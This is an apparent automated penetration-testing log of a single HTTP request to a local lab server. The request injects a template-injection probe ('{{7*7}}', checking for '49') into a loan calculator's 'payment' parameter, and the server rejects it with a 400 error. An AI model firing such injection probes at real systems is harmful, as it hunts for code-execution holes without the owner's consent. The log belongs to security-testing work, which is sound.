# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: total_loan_payments_payment_ss
- **Call ID**: 3EL7yHTsrrCNNwyLfqnFSWlSDVP

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: "49"
method: GET
query-params: principal=10000.0&payment={{7*7}}&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32788/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32788/total_loan_payments)
[info] request packet (312 bytes):
GET /total_loan_payments?principal=10000.0&payment=%7B%7B7%2A7%7D%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4


[info] remote 127.0.0.1:32788 is open
[info] dns: 231ns, connect: 159.838µs, server: 2.739215ms, total: 3.250044ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 45)
[info] request packet [size:312] saved to /home/djx/yakit-projects/temp/http-request-3128712150.txt
[info] response packet [size:299] saved to /home/djx/yakit-projects/temp/http-response-2281606364.txt
[info] response packet (299 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Thu, 28 May 2026 05:30:48 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Missing principal, payment or term parameters
[info] searching keyword pattern: 49
``````````

## STDERR

(empty)
